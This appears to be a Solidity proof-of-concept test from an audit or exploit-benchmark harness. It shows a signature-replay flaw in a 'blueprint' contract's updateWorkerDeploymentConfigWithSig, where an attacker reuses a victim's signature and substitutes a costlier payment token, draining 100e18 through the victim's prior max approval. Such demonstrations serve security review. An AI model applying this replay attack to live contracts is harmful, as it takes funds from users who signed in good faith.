// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9109_L06_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC20 tokenA = new MockERC20();
        _configure(address(tokenA));

        // Victim approves the protocol's payment token (mockToken) with max allowance,
        // even though their intended token for this request is tokenA (cost 0).
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("L06-project");
        bytes32 requestID = _createDeployment(victim, pid, address(tokenA));

        string memory cfg = "updated-config";
        (bytes memory sig,) = generateSignature(pid, cfg, "app.crestal.network");

        // Victim's intended call: update config paying with tokenA (cost 0).
        uint256 beforeVictim = mockToken.balanceOf(victim);
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(tokenA), pid, requestID, cfg, sig);
        assertEq(mockToken.balanceOf(victim), beforeVictim, "victim should pay 0 with intended tokenA");

        // Attacker replays the same signature but steers the fee to mockToken (cost 100e18).
        uint256 beforeFee = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, cfg, sig);

        uint256 victimLoss = beforeVictim - mockToken.balanceOf(victim);
        uint256 feeGain = mockToken.balanceOf(blueprint.feeCollectionWalletAddress()) - beforeFee;

        _impact("victim_loss", victimLoss);
        _impact("attacker_gain", 0);

        assertEq(victimLoss, 100e18, "victim not charged attacker-chosen token cost");
        assertEq(feeGain, 100e18, "fee wallet did not receive attacker-chosen cost");
    }

    function _configure(address tokenA) private {
        blueprint.addPaymentAddress(tokenA);
        blueprint.setCreateAgentTokenCost(tokenA, 0);
        blueprint.setUpdateCreateAgentTokenCost(tokenA, 0);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createDeployment(address victim, bytes32 pid, address tokenA)
        private
        returns (bytes32 requestID)
    {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            pid,
            "proposal",
            address(0x1234),
            "https://server",
            tokenA
        );
    }
}
